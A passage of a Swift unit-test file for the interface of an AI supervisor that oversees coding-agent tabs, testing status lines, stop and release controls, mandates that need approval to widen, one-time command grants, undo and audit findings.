        runner.expect(busy?.label ?? "", equals: "Supervisor — 2 waiting for you", "spoken count")
        runner.expect(SupervisorRailEntry.make(mode: "shadow", openItems: 140)?.badgeText ?? "", equals: "99+", "clamped to the rail")
    }
    runner.test("the badge is the Needs you count of supervisor items") {
        func item(_ id: String, _ state: String) -> SupervisorInboxItem {
            SupervisorInboxItem(id: id, createdAt: "2026-10-31T10:00:00Z", sessionId: id == "t" ? nil : "s1", kind: "confirm",
                                escalatedBecause: .init(code: "human-only", label: "Only you can push"), state: state)
        }
        let items = [item("a", "open"), item("b", "open"), item("t", "open"), item("c", "resolved"), item("d", "dismissed")]
        let open = SupervisorInboxLayout(items: items, expandedTabs: []).total
        runner.expect(SupervisorRailEntry.make(mode: "shadow", openItems: open)?.badge ?? -1, equals: 3, "settled cards are not counted")
    }
    runner.test("no running job is Paused; a running job is waiting, named, with elapsed time") {
        let now = ISO8601DateFormatter().date(from: "2026-10-31T12:00:00Z")!
        runner.expect(PlanPauseBanner.make(jobs: [], now: now), equals: .paused, "no job")
        let build = BackgroundJobWait(id: "j1", command: "pnpm build", reason: "production build", startedAt: "2026-10-31T11:57:30.123Z")
        runner.expect(PlanPauseBanner.make(jobs: [build], now: now),
                      equals: .waitingOnJob(name: "production build", detail: "Running for 2 min · the tab resumes when it finishes"),
                      "named by its reason")
        let bare = BackgroundJobWait(id: "j2", command: "npx playwright test", reason: " ", startedAt: "not a date")
        runner.expect(PlanPauseBanner.make(jobs: [bare], now: now),
                      equals: .waitingOnJob(name: "npx playwright test", detail: "The tab resumes when it finishes"),
                      "no reason: the command; no parseable start: no elapsed time")
        runner.expect(PlanPauseBanner.make(jobs: [bare, build], now: now),
                      equals: .waitingOnJob(name: "production build", detail: "Running for 2 min · +1 more job · the tab resumes when it finishes"),
                      "the oldest job leads")
        runner.expect(PlanPauseBanner.elapsed(20), equals: "under a minute", "seconds")
        runner.expect(PlanPauseBanner.elapsed(3_900), equals: "1 h 5 min", "hours")
    }
}

runner.suite("supervisor-workspace") {
    func strip(_ st: SupervisorStatus?, feed: Bool = true, token: String? = nil) -> SupervisorStrip {
        SupervisorStrip.make(status: st, feedConnected: feed, tokenError: token, now: supNow, timeZone: supUTC)
    }
    runner.test("the inspector defaults to Work and never restores to Rights or Settings") {
        runner.expect(SupervisorInspectorSegment.restored(nil), equals: .work, "nothing stored")
        runner.expect(SupervisorInspectorSegment.restored("today"), equals: .today, "today restores")
        runner.expect(SupervisorInspectorSegment.restored("settings"), equals: .work, "settings is never the default")
        runner.expect(SupervisorInspectorSegment.restored("rights"), equals: .work, "nor are the rights")
        runner.expect(SupervisorInspectorSegment.restored("needs-you"), equals: .work, "no Needs you part exists")
        runner.expect(SupervisorInspectorSegment.restored("queue"), equals: .work, "a part that is a page now")
        runner.expect(SupervisorInspectorSegment.allCases.map(\.title), equals: ["Today", "Work", "Rights", "Settings"], "four parts, no inbox list")
    }
    runner.test("every page is behind one part, and none is there twice") {
        let listed = SupervisorInspectorSegment.allCases.flatMap { SupervisorPage.pages(in: $0) }
        runner.expect(Set(listed).count, equals: listed.count, "once each")
        runner.expect(Set(listed), equals: Set(SupervisorPage.allCases).subtracting([.rights]), "all but the part itself")
        runner.expect(SupervisorPage.pages(in: .today), equals: [.report, .log], "today")
        runner.expect(SupervisorPage.pages(in: .rights), equals: [], "rights are one page")
        runner.expect(Set(listed.map(\.title)).count, equals: listed.count, "titles differ")
    }
    runner.test("the right column is covered only while open and enabled") {
        runner.expect(SupervisorWorkspace.coversRightColumn(open: true, mode: "shadow"), equals: true, "enabled")
        runner.expect(SupervisorWorkspace.coversRightColumn(open: true, mode: "off"), equals: false, "off keeps the tab's Brain and chat")
        runner.expect(SupervisorWorkspace.coversRightColumn(open: false, mode: "autonomous"), equals: false, "closed")
        runner.expect(SupervisorWorkspace.coversRightColumn(open: true, mode: nil), equals: false, "unknown")
    }
    runner.test("the header's mode does not repeat the for-you count") {
        runner.expect(SupervisorWorkspace.headerMode(strip(supStatus(open: 2))), equals: "Shadow", "count dropped")
        let auto = supStatus(mode: "autonomous", autonomy: ["questions": "autonomous", "nudges": "autonomous"], open: 3)
        runner.expect(SupervisorWorkspace.headerMode(strip(auto)), equals: "Autonomous · 2 of 4", "categories kept")
        let waking = supStatus(run: "waking", currentWake: .init(wakeId: "w", startedAt: "2026-10-30T13:59:00Z", itemCount: 3))
        runner.expect(SupervisorWorkspace.headerMode(strip(waking)), equals: "Waking · 3 items", "items kept")
    }
    runner.test("disabling closes the workspace; starting does not") {
        runner.expect(SupervisorWorkspace.staysOpen(after: "shadow", "off"), equals: false, "disable closes it")
        runner.expect(SupervisorWorkspace.staysOpen(after: "off", "shadow"), equals: true, "start in shadow stays")
        runner.expect(SupervisorWorkspace.staysOpen(after: "shadow", "autonomous"), equals: true, "autonomy stays")
    }
    runner.test("the pane line: one short word, dropped when a chip says it") {
        runner.expect(SupervisorPaneLine.make(strip(nil)) == nil, "off: the off line instead")
        let shadow = SupervisorPaneLine.make(strip(supStatus()))
        runner.expect(shadow?.word ?? "", equals: "Shadow", "shadow word")
        runner.expect(shadow?.showsPause ?? false, equals: true, "pause")
        runner.expect(shadow?.chip == nil, "no chip")
        let waking = SupervisorPaneLine.make(strip(supStatus(run: "waking", currentWake: .init(wakeId: "w", startedAt: "2026-10-30T13:59:00Z", itemCount: 3))))
        runner.expect(waking?.word ?? "", equals: "Working", "a wake")
        runner.expect(waking?.chip == nil, "one red button on the line, not two: Kill is in the menu and on its shortcut")
        runner.expect(waking?.showsStop ?? false, equals: true, "the stop ends a wake too")
        runner.expect(waking?.showsPause ?? false, equals: true, "pause stays beside it")
        let paused = SupervisorPaneLine.make(strip(supStatus(run: "paused", pause: .init(reason: "user", at: "2026-10-30T13:50:00Z"))))
        runner.expect(paused?.word == nil, "paused: the glyph and Resume say it")
        runner.expect(paused?.chip, equals: .resume(enabled: true), "Resume")
        runner.expect(paused?.showsPause ?? true, equals: false, "no Pause while paused")
        let cap = SupervisorPaneLine.make(strip(supStatus(run: "paused", pause: .init(reason: "budget", at: nil), spent: 10, cap: 10, level: "reached")))
        runner.expect(cap?.word ?? "", equals: "At daily cap", "at the cap")
        runner.expect(cap?.chip == nil, "Raise cap lives on the guardrail row, not the line")
        let near = SupervisorPaneLine.make(strip(supStatus(spent: 8.4, cap: 10, level: "near")))
        runner.expect(near?.word == nil, "near the cap: the meter replaces the word")
        runner.expect(near?.meter?.level ?? "", equals: "near", "orange meter")
        runner.expect(SupervisorPaneLine.make(strip(supStatus(), feed: false))?.word ?? "", equals: "Reconnecting", "disconnected")
        runner.expect(SupervisorPaneLine.make(strip(supStatus(), token: "/x/token"))?.showsPause ?? true, equals: false, "no control, no pause")
        for w in SupervisorPaneLine.words { runner.expect(w.count <= 12, "\(w) fits at 260 pt") }
        runner.expect((shadow?.sentence ?? "").hasPrefix("Shadow"), "the full sentence is the help and the VoiceOver value")
    }
    runner.test("the Brain re-targeted: existing profiles only, captions in words") {
        let idle = SupervisorBrainFace.make(strip: strip(supStatus()), status: supStatus(), openTabs: 6, following: ["fix-flags"], now: supNow, timeZone: supUTC)
        runner.expect(idle.profile, equals: .idle, "idle")
        runner.expect(idle.state, equals: "idle", "state")
        runner.expect(idle.summary, equals: "watching 4 of 6 · woke 2m ago · following fix-flags", "summary; the long follow title truncates last")
        let wakingStatus = supStatus(run: "waking", currentWake: .init(wakeId: "w", startedAt: "2026-10-30T13:59:00Z", itemCount: 3))
        let waking = SupervisorBrainFace.make(strip: strip(wakingStatus), status: wakingStatus, openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(waking.profile, equals: .thinking, "a wake thinks")
        runner.expect(waking.state, equals: "waking · 3 items", "items")
        let why = SupervisorStatus.decodeEnvelope(Data(#"{"state":{},"status":{"projectId":"p","revision":3,"mode":"shadow","autonomy":{},"run":"waking","pause":null,"currentWake":{"wakeId":"w","startedAt":"2026-10-30T13:59:00Z","itemCount":2,"triggers":["question","job-ended"]},"queuedEvents":0,"lastWake":{"wakeId":"v","at":"2026-10-30T13:58:00Z","outcome":"ok","triggers":["turn-ended"]},"health":"ok","watchedTabs":4,"openEscalations":0,"budget":{"capUsd":10,"spentUsd":0,"resetsAt":"2026-10-31T00:00:00Z","level":"ok"}}}"#.utf8))
        let now = SupervisorBrainFace.make(strip: strip(why ?? supStatus()), status: why, openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(now.summary, equals: "A tab asked a question, a background job ended", "while it works: what woke it")
        runner.expect(strip(why ?? supStatus()).help ?? "", equals: "A tab asked a question, a background job ended", "and on the strip")
        let rested = supStatus(lastWake: .init(wakeId: "v", at: "2026-10-30T13:58:00Z", outcome: "ok", triggers: ["turn-ended"]))
        runner.expect(SupervisorBrainFace.make(strip: strip(rested), status: rested, openTabs: 6, following: [], now: supNow, timeZone: supUTC).summary,
                      equals: "watching 4 of 6 · woke 2m ago: a turn ended", "afterwards: what had woken it")
        let pausedStatus = supStatus(run: "paused", pause: .init(reason: "user", at: "2026-10-30T13:50:00Z"), queued: 3)
        let paused = SupervisorBrainFace.make(strip: strip(pausedStatus), status: pausedStatus, openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(paused.profile, equals: .idle, "paused is idle, no new profile")
        runner.expect(paused.still, equals: true, "drawn through the Reduce Motion path")
        runner.expect(paused.summary, equals: "paused by you 13:50 · 3 events queued", "summary from the strip")
        let capStatus = supStatus(run: "paused", pause: .init(reason: "budget", at: nil), spent: 10, cap: 10, level: "reached")
        let cap = SupervisorBrainFace.make(strip: strip(capStatus), status: capStatus, openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(cap.state, equals: "paused · daily cap", "cap")
        runner.expect(cap.glyph ?? "", equals: "exclamationmark.triangle.fill", "a glyph, not only colour")
        let failed = SupervisorBrainFace.make(strip: strip(supStatus(health: "failed")), status: supStatus(health: "failed"), openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(failed.profile, equals: .error, "failed")
        let disc = SupervisorBrainFace.make(strip: strip(supStatus(), feed: false), status: supStatus(), openTabs: 6, following: [], now: supNow, timeZone: supUTC)
        runner.expect(disc.state, equals: "unknown", "numbers hidden while disconnected")
        runner.expect(disc.summary.contains("$"), equals: false, "no stale money")
        runner.expect(idle.accessibilityValue.hasPrefix("idle."), "spoken in words")
    }
}

// MARK: - The supervisor's newer screens (docs/design/supervisor-screens.md)

private func supJSON(_ s: String) -> SupervisorJSON { SupervisorJSON.parse(Data(s.utf8)) ?? .null }

runner.suite("supervisor-stop") {
    func strip(_ st: SupervisorStatus?, feed: Bool = true) -> SupervisorStrip {
        SupervisorStrip.make(status: st, feedConnected: feed, tokenError: nil, now: supNow, timeZone: supUTC)
    }
    func status(_ stop: String, mode: String = "shadow") -> SupervisorStatus? {
        SupervisorStatus.decodeEnvelope(Data(#"{"state":{},"status":{"projectId":"p","revision":3,"mode":"\#(mode)","autonomy":{},"run":"idle","queuedEvents":0,"health":"ok","watchedTabs":1,"openEscalations":0,"budget":{"capUsd":10,"spentUsd":0,"level":"ok"},"newTabs":{"level":"observe","at":null,"by":"user"}\#(stop)}}"#.utf8))
    }
    let full = #","stop":{"at":"2026-10-30T13:50:00Z","by":"user","tabs":true,"ended":{"running":["wake","merge"],"wakeId":"w","merge":{"branch":"b"},"tabs":["s1","s2"]},"ending":["merge"],"reason":"x"}"#
    runner.test("a stop is on the status, and says what it ended") {
        let s = status(full)
        runner.expect(s?.stop?.headline(now: supNow, timeZone: supUTC) ?? "", equals: "Stopped by you at 13:50", "headline")
        runner.expect(s?.stop?.lines ?? [], equals: ["Ended: its own work, the work of 2 tabs.", "Still ending: the merge.",
                                                     "Nothing starts until you release it, also after a restart."], "lines")
        runner.expect(s?.newTabs?.level ?? "", equals: "observe", "level of new tabs")
        runner.expect(status("")?.stop == nil, "no stop")
        runner.expect(status(#","stop":null"#)?.stop == nil, "null is no stop")
    }
    runner.test("a stop nobody could read is a stop") {
        let s = status(#","stop":{"at":null,"by":null,"tabs":false,"ended":null,"ending":[],"reason":"damaged"}"#)
        runner.expect(s?.stop?.headline(now: supNow, timeZone: supUTC) ?? "", equals: "Everything is stopped", "no time, no author")
        runner.expect(strip(s).state, equals: .stopped, "stopped")
    }
    runner.test("stopped wins over every other state, also with the supervisor off") {
        for mode in ["off", "shadow", "autonomous"] {
            let s = strip(status(full, mode: mode))
            runner.expect(s.state, equals: .stopped, mode)
            runner.expect(s.primary, equals: .release, "\(mode): release")
            runner.expect(s.showKill, equals: false, "\(mode): nothing left to kill")
        }
        let line = SupervisorPaneLine.make(strip(status(full, mode: "off")))
        runner.expect(line?.word ?? "", equals: "Stopped", "the line says so")
        runner.expect(line?.chip, equals: .release, "and offers the release")
        runner.expect(line?.showsStop ?? true, equals: false, "not a second stop")
        runner.expect(SupervisorPaneLine.make(strip(supStatus()))?.showsStop ?? false, equals: true, "else the stop is always there")
        runner.expect(SupervisorPaneLine.make(strip(supStatus(), feed: false))?.showsStop ?? false, equals: true, "also without the live feed")
    }
    runner.test("the stop and its end are announced") {
        runner.expect(SupervisorStrip.announcement(from: .waking, to: .stopped) ?? "", equals: "Everything is stopped", "stop")
        runner.expect(SupervisorStrip.announcement(from: .stopped, to: .shadow) ?? "", equals: "Stop released", "release")
        runner.expect(SupervisorStrip.announcement(from: .stopped, to: .off) ?? "", equals: "Stop released", "release while off")
    }
    runner.test("who stopped it, by name or as another program") {
        runner.expect(SupervisorLabels.person("user"), equals: "you", "user")
        runner.expect(SupervisorLabels.person("owner"), equals: "you", "owner")
        runner.expect(SupervisorLabels.person("external"), equals: "another program", "external")
        runner.expect(SupervisorLabels.person("external (night watch)"), equals: "another program (night watch)", "with the name it gives itself")
        runner.expect(SupervisorLabels.person("supervisor"), equals: "the supervisor", "supervisor")
    }
    runner.test("raising the level of new tabs asks, lowering does not") {
        runner.expect(SupervisorNewTabs.widens(from: "off", to: "observe"), "up")
        runner.expect(SupervisorNewTabs.widens(from: nil, to: "observe"), "unknown counts as off")
        runner.expect(!SupervisorNewTabs.widens(from: "answer-questions", to: "observe"), "down")
        runner.expect(!SupervisorNewTabs.widens(from: "observe", to: "observe"), "same")
        runner.expect(SupervisorNewTabs.widens(from: "observe", to: "all"), "an unknown level asks")
    }
}

runner.suite("supervisor-rights") {
    let view = #"{"mandates":[{"id":"m1","category":"questions","label":"Tab questions","mode":"on","tabs":"watched","perDay":12,"rules":[],"createdAt":"2026-10-20T10:00:00Z","expiresAt":"2026-11-28T10:00:00Z","cardId":"c","withdrawn":false,"state":"active","why":null,"text":["It may answer."]},{"id":"m2","category":"plans","mode":"shadow","tabs":"opened","perDay":5,"expiresAt":"2026-11-01T10:00:00Z","state":"refused","why":"it is wider than what you last approved"},{"id":"m3","category":"confirms","mode":"on","tabs":"all","perDay":40,"rules":["gated"],"expiresAt":"2026-11-02T10:00:00Z","state":"active","program":"night watch"},{"id":"m4","category":"close","mode":"on","state":"withdrawn"},{"category":"no id"},7],"categories":[{"id":"questions","label":"Tab questions","what":"It may answer.","needs":"answer-questions","stats":{"would":4,"paired":20,"agreed":19,"covered":9,"notCovered":3,"reasons":[{"code":"word","what":"a release","count":2},{"code":"brand-new","what":"","count":1}]}},{"id":"plans"}],"rules":["gated"],"forPrograms":["confirms","migrations"],"maxDays":90,"maxPerDay":200,"later":{"x":1}}"#
    let v = SupervisorMandates.read(Data(view.utf8))
    runner.test("mandates: what is unknown is skipped, never the answer") {
        runner.expect(v?.mandates.map(\.id) ?? [], equals: ["m1", "m2", "m3", "m4"], "records with an id")
        runner.expect(v?.forSupervisor.map(\.id) ?? [], equals: ["m2", "m1"], "what no longer counts comes first, what is over is gone")
        runner.expect(v?.programs.map(\.id) ?? [], equals: ["m3"], "another program's are apart")
        runner.expect(v?.mandates[0].line(now: supNow, timeZone: supUTC) ?? "", equals: "On · 12 a day · tabs it watches · until 28 Nov", "line")
        runner.expect(v?.mandates[1].line(now: supNow, timeZone: supUTC) ?? "", equals: "No longer counts: it is wider than what you last approved", "why")
        runner.expect(v?.mandates[1].label ?? "", equals: "Plans", "a label without the engine's")
        runner.expect(v?.mandates[2].line(now: supNow, timeZone: supUTC) ?? "", equals: "On · 40 a day · until 2 Nov", "a program has every tab")
        runner.expect(SupervisorMandates.read(Data("[]".utf8)) == nil, "another shape is no answer")
        runner.expect(SupervisorMandates.read(Data("{}".utf8))?.maxDays, equals: 90, "missing limits fall back to the engine's")
    }
    runner.test("agreement is said in numbers, proven only with enough of them") {
        let c = v?.category("questions")
        runner.expect(c?.agreementLine ?? "", equals: "Would have done the same as you 19 of 20 times.", "line")
        runner.expect(c?.isProven ?? false, equals: true, "20 pairs, 95 %")
        runner.expect(SupervisorMandateCategory(id: "x", paired: 19, agreed: 19).isProven, equals: false, "too few")
        runner.expect(SupervisorMandateCategory(id: "x", paired: 30, agreed: 26).isProven, equals: false, "too often another answer")
        runner.expect(SupervisorMandateCategory(id: "x").agreementLine == nil, "nothing to say yet")
        runner.expect(c?.misses.map(\.code) ?? [], equals: ["word", "brand-new"], "misses")
    }
    runner.test("without a mandate there is one suggestion, with one there is none") {
        let none = SupervisorMandates(categories: [.init(id: "plans"), .init(id: "questions")])
        runner.expect(none.suggestion?.id ?? "", equals: "questions", "tab questions first")
        runner.expect(v?.suggestion == nil, "not beside a mandate")
        let d = SupervisorMandateDraft(category: "questions", view: none, now: supNow)
        runner.expect(d.on, equals: false, "in shadow")
        runner.expect(d.perDay, equals: 20, "20 a day")
        runner.expect(d.tabs, equals: "watched", "tabs it watches")
        runner.expect(d.problem(none, now: supNow) == nil, "ready to send")
    }
    runner.test("narrower goes at once, wider over a card, one wider thing decides") {
        let m = v!.mandates[0]
        var d = SupervisorMandateDraft(m)
        runner.expect(d.change(from: m), equals: .none, "nothing changed")
        d.perDay = 5
        runner.expect(d.change(from: m), equals: .narrower, "fewer")
        let body = d.narrowBody(projectId: "p", from: m)
        runner.expect(body["perDay"] as? Int, equals: 5, "the changed value")
        runner.expect(body["expiresAt"] == nil && body["mode"] == nil && body["tabs"] == nil, "and only that")
        d.tabs = "opened"; d.on = false
        runner.expect(d.change(from: m), equals: .narrower, "all narrower")
        d.expiresAt = d.expiresAt.addingTimeInterval(86_400)
        runner.expect(d.change(from: m), equals: .wider, "a later end is wider")
        d = SupervisorMandateDraft(m); d.perDay = 13
        runner.expect(d.change(from: m), equals: .wider, "one more a day")
        d = SupervisorMandateDraft(m); d.category = "plans"
        runner.expect(d.change(from: m), equals: .wider, "another category is a new one")
        runner.expect(SupervisorMandateDraft(v!.mandates[1]).change(from: v!.mandates[1]), equals: .wider, "one that counts for nothing is given anew")
    }
    runner.test("own words are off until ticked, for new tabs only, and widen a mandate") {
        var d = SupervisorMandateDraft(category: "open", view: v!, now: supNow)
        runner.expect(d.proposeBody(projectId: "p")["ownWords"] == nil, "off")
        d.ownWords = true
        runner.expect(d.proposeBody(projectId: "p")["ownWords"] as? Bool, equals: true, "ticked")
        d.category = "questions"
        runner.expect(d.proposeBody(projectId: "p")["ownWords"] == nil, "for nothing else")
        let m = SupervisorMandate(id: "m", category: "open", on: true, perDay: 5, expiresAt: "2099-01-01T00:00:00.000Z")
        var w = SupervisorMandateDraft(m)
        w.ownWords = true
        runner.expect(w.change(from: m), equals: .wider, "over a card")
        let given = SupervisorMandate(id: "m", category: "open", on: true, perDay: 5, expiresAt: "2099-01-01T00:00:00.000Z", ownWords: true)
        var n = SupervisorMandateDraft(given)
        n.ownWords = false
        runner.expect(n.change(from: given), equals: .narrower, "taken back at once")
        runner.expect(n.narrowBody(projectId: "p", from: given)["ownWords"] as? Bool, equals: false, "and said")
        runner.expect(given.line().contains("in its own words"), "the row says it")
    }
    runner.test("a proposal names what the engine asks for") {
        var d = SupervisorMandateDraft(category: "confirms", view: v!, now: supNow)
        runner.expect(d.proposeBody(projectId: "p")["rules"] as? [String] ?? [], equals: ["gated"], "confirms name their rule")
        runner.expect(d.proposeBody(projectId: "p")["program"] == nil, "no program")
        d.category = "plans"
        runner.expect(d.proposeBody(projectId: "p")["rules"] == nil, "no rule elsewhere")
        let p = SupervisorMandateDraft(category: "confirms", view: v!, program: "night watch", now: supNow).proposeBody(projectId: "p")
        runner.expect(p["mode"] as? String ?? "", equals: "on", "a switch is on")
        runner.expect(p["tabs"] as? String ?? "", equals: "all", "for every tab")
        d.perDay = 0
        runner.expect(d.problem(v!, now: supNow) ?? "", equals: "A day takes 1 to 200.", "number")
        d.perDay = 5; d.expiresAt = supNow.addingTimeInterval(91 * 86_400)
        runner.expect(d.problem(v!, now: supNow) ?? "", equals: "A mandate ends after 90 days at the latest.", "end")
        var cal = Calendar(identifier: .gregorian); cal.timeZone = supUTC
        let last = SupervisorMandateDraft.end(of: supNow.addingTimeInterval(90 * 86_400), view: v!, now: supNow, calendar: cal)
        d.expiresAt = last
        runner.expect(d.problem(v!, now: supNow) == nil, "the last day on offer can be sent")
        runner.expect(SupervisorDates.iso(SupervisorMandateDraft.end(of: supNow, view: v!, now: supNow, calendar: cal)), equals: "2026-10-30T23:59:00.000Z", "a day counts to its end")
    }
    runner.test("allow once: what is open, and a command that names its folder") {
        let g = SupervisorGrants.read(Data(#"{"grants":[{"id":"g1","marvinSessionId":"s1","tabTitle":"Fix login","rawAct":{"toolName":"Bash","input":{"command":"cd /w/a && make demo"},"summary":"Run make demo"},"expiresAt":"2026-10-30T16:30:00Z","state":"waiting"},{"id":"g2","state":"used","endedAt":"2026-10-29T09:10:00Z"},{"id":"g3","state":"refused","why":"the ledger says that it was used"}],"error":null,"maxHours":24}"#.utf8))
        runner.expect(g?.grants.map { $0.tabTitle ?? "-" } ?? [], equals: ["Fix login", "-", "-"], "the tab's title comes with it")
        runner.expect(g?.open.map(\.id) ?? [], equals: ["g1", "g3"], "a used one is in Decided for you")
        runner.expect(g?.grants[0].act.full ?? "", equals: "cd /w/a && make demo", "the whole command")
        runner.expect(g?.grants[0].line(now: supNow, timeZone: supUTC) ?? "", equals: "Not used yet · until 16:30", "line")
        runner.expect(g?.grants[1].line(now: supNow, timeZone: supUTC) ?? "", equals: "Used Yesterday 09:10", "used")
        runner.expect(SupervisorGrants.command("make demo ", folder: "/w/a"), equals: "cd /w/a && make demo", "the folder is added")
        runner.expect(SupervisorGrants.command("cd /w/a && make demo", folder: "/w/a"), equals: "cd /w/a && make demo", "once")
        runner.expect(SupervisorGrants.command("ls", folder: "/w/my tab"), equals: "cd '/w/my tab' && ls", "quoted")
        runner.expect(SupervisorGrants.command("  ", folder: "/w/a"), equals: "", "nothing typed is nothing")
    }
    runner.test("an act in words, a command as it stands") {
        func act(_ json: String) -> SupervisorAct { SupervisorAct(SupervisorJSON.parse(Data(json.utf8)) ?? .null) ?? SupervisorAct(summary: "?") }
        func words(_ json: String) -> String { act(json).words { $0 == "s1" ? "Fix login" : nil } }
        let bash = act(#"{"toolName":"Bash","input":{"command":"cd /w/a && make demo\nls"},"summary":"cd /w/a && make demo"}"#)
        runner.expect(bash.isCommand, equals: true, "a command")
        runner.expect(bash.words { _ in nil }, equals: "cd /w/a && make demo\nls", "never in other words")
        runner.expect(words(#"{"toolName":"close_session","input":{"marvinSessionId":"s1","worktree":"discard"},"summary":"Close tab s1"}"#),
                      equals: "Close the tab “Fix login”, and delete its folder and its branch", "what is lost is said")
        runner.expect(words(#"{"toolName":"close_session","input":{"marvinSessionId":"gone","worktree":"merge"},"summary":"Close tab gone"}"#),
                      equals: "Close a tab and merge its branch into the current branch", "no id for a tab without a title")
        runner.expect(words(#"{"toolName":"set_posture","input":{"marvinSessionId":"s1","posture":{"permissionStrategy":"gated","effort":"high"}},"summary":"x"}"#),
                      equals: "Change the tab “Fix login”: effort to high, permissions to gated", "settings")
        runner.expect(words(#"{"toolName":"send","input":{"marvinSessionId":"s1","message":"Run the tests."},"summary":"x"}"#), equals: "Send to the tab “Fix login”: Run the tests.", "message")
        runner.expect(words(#"{"toolName":"answer","input":{"answers":{"Store?":["Memory","Disk"]},"other":{"Name?":"cache"}},"summary":"x"}"#),
                      equals: "Answer: Store? → Memory, Disk; Name? → cache", "answers")
        runner.expect(words(#"{"toolName":"propose_queue","input":{"entries":[{"title":"One"},{"title":"Two"}]},"summary":"x"}"#),
                      equals: "Open 2 tabs, one after another, each in a folder of its own: “One”, “Two”", "queue")
        runner.expect(words(#"{"toolName":"new_session","input":{"title":"Docs","firstMessage":"Write the guide."},"summary":"x"}"#),
                      equals: "Open the new tab “Docs” in a folder of its own. It starts with: Write the guide.", "new tab")
        runner.expect(words(#"{"toolName":"Edit","input":{"file_path":"/w/a/b.txt","old_string":"1","new_string":"2"},"summary":"x"}"#), equals: "Change the file /w/a/b.txt", "file")
        runner.expect(words(#"{"toolName":"moon_rise","input":{"a":1},"summary":"moon_rise"}"#), equals: "Moon rise", "an unknown one reads as words")
        runner.expect(words(#"{"toolName":"moon_rise","input":{"marvinSessionId":"s1"},"summary":"Light up tab s1 now"}"#), equals: "Light up the tab “Fix login” now", "the engine's own sentence, with the title")
        runner.expect(act(#"{"toolName":"send","input":{"cut":"{\"message\":\"abc"},"summary":"Send to tab s1: abc"}"#).words(tab: "s1") { _ in "Fix login" },
                      equals: "Send to the tab “Fix login”: abc", "a cut one goes by the tab of its line")
        runner.expect(act(#"{"toolName":"send","input":{"cut":"abc"},"summary":"x"}"#).full, equals: "abc\n… The log kept only this much.", "a cut one says so")
    }
    runner.test("decided for you: undo, the author, the outcome") {
        let id = "0b7c2f8e-0000-4000-8000-000000000001"
        let other = "0b7c2f8e-0000-4000-8000-000000000002"
        let d = SupervisorDecision.readAll(Data(#"{"decided":[{"id":"\#(id)","at":"2026-10-30T13:00:00Z","by":"supervisor","verb":"close_session","tab":"s1","category":"close","label":"Merged tabs","mandateId":"m1","grantId":null,"reason":"merged","grounds":[{"kind":"plan","ref":"plan:3","provenance":"strong"}],"rawAct":{"toolName":"close_session","input":{"marvinSessionId":"s1"},"summary":"Close the tab"},"outcome":"done","undoneAt":null,"undo":{"possible":true,"what":"opens the tab again"}},{"id":"\#(other)","at":"2026-10-29T13:00:00Z","by":"external","verb":"confirm","label":"Ordinary permission cards","outcome":"unknown","undo":{"possible":false,"why":"The tab has done it."}},{"at":"no id"}]}"#.utf8)) ?? []
        runner.expect(d.map(\.id), equals: [id, other], "two acts")
        runner.expect(d[0].undo, equals: .possible("opens the tab again"), "undo")
        runner.expect(d[0].outcomeLabel == nil, "done needs no word")
        runner.expect(d[1].undo, equals: .impossible("The tab has done it."), "why not")
        runner.expect(d[1].isExternal, equals: true, "another program")
        runner.expect(d[1].outcomeLabel ?? "", equals: "Not known if it happened", "an unknown end is said")
        runner.expect(d[0].headline { _ in "Fix login" }, equals: "Close the tab “Fix login” and keep its branch", "in words, with the tab's title")
        runner.expect(d[1].headline { _ in nil }, equals: "Answer to a permission card", "a headline without a raw act")
        runner.expect(SupervisorDecision.days(d, now: supNow, timeZone: supUTC).map(\.title), equals: ["Today", "Yesterday"], "by day")
        let gone = SupervisorDecision.readAll(Data(#"{"decided":[{"id":"x","at":"2026-10-30T13:00:00Z","by":"supervisor","verb":"close_session","tab":"s9","tabTitle":"Old import","label":"Merged tabs","rawAct":{"toolName":"close_session","input":{"marvinSessionId":"s9"},"summary":"Close the tab"},"outcome":"done","undo":{"possible":false,"why":"-"}}]}"#.utf8))?.first
        runner.expect(gone?.tabTitle ?? "", equals: "Old import", "a closed tab has its title")
        runner.expect(gone?.headline { _ in nil } ?? "", equals: "Close the tab “Old import” and keep its branch", "also in the sentence")
        let audit = SupervisorAudit.read(Data(#"{"ok":true,"report":"x","findingCount":2,"findings":[{"title":"Outside its mandate","class":"mandate","severity":"high","claim":"c","evidence":"2026-10-30 close_session s1","ledgerIds":["\#(id)"],"suggest":"look"},{"title":"A loop","evidence":"names \#(other) in passing","ledgerIds":[]}],"costUsd":0.25}"#.utf8))
        runner.expect(audit?.findings(about: d[0]).map(\.title) ?? [], equals: ["Outside its mandate"], "beside its act")
        runner.expect(audit?.findings(about: d[1]).count ?? -1, equals: 0, "not beside another")
        runner.expect(audit?.others(d).map(\.title) ?? [], equals: ["A loop"], "the rest apart")
        runner.expect(audit?.summary() ?? "", equals: "Checked: 2 findings · cost $0.25", "summary")
        runner.expect(SupervisorAudit.read(Data(#"{"ok":false}"#.utf8)) == nil, "a failed check is no clean one")
        let kept = SupervisorAudit.last(Data(#"{"last":{"at":"2026-10-30T09:12:00Z","costUsd":0.25,"findings":[{"title":"A loop","evidence":"","ledgerIds":["\#(other)"]}]}}"#.utf8))
        runner.expect(kept?.summary(now: supNow, timeZone: supUTC) ?? "", equals: "Checked today 09:12: 1 finding · cost $0.25", "the one that is kept says when")
        runner.expect(kept?.findings(about: d[1]).map(\.title) ?? [], equals: ["A loop"], "and stands beside its act")
        runner.expect(SupervisorAudit.last(Data(#"{"last":null}"#.utf8)) == nil, "none yet")
    }
}

/// The codes the engine can send, read from its own source, so that a new one without words fails here.
/// Not a Rust parser: it follows the arguments of a call, which is how the engine names its codes.
private enum EngineSource {
    static let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()

    /// Each file without its comments and its tests.
    static let files: [String: String] = {
        var out: [String: String] = [:]
        let src = root.appendingPathComponent("rust/supervisor/src")
        let all = FileManager.default.enumerator(at: src, includingPropertiesForKeys: nil)
        while let f = all?.nextObject() as? URL {
            guard f.pathExtension == "rs", let text = try? String(contentsOf: f, encoding: .utf8) else { continue }
            let code = text.components(separatedBy: "#[cfg(test)]\nmod ")[0].components(separatedBy: "#[cfg(test)]\n#[allow")[0]
            // Two folders may have a file of the same name.
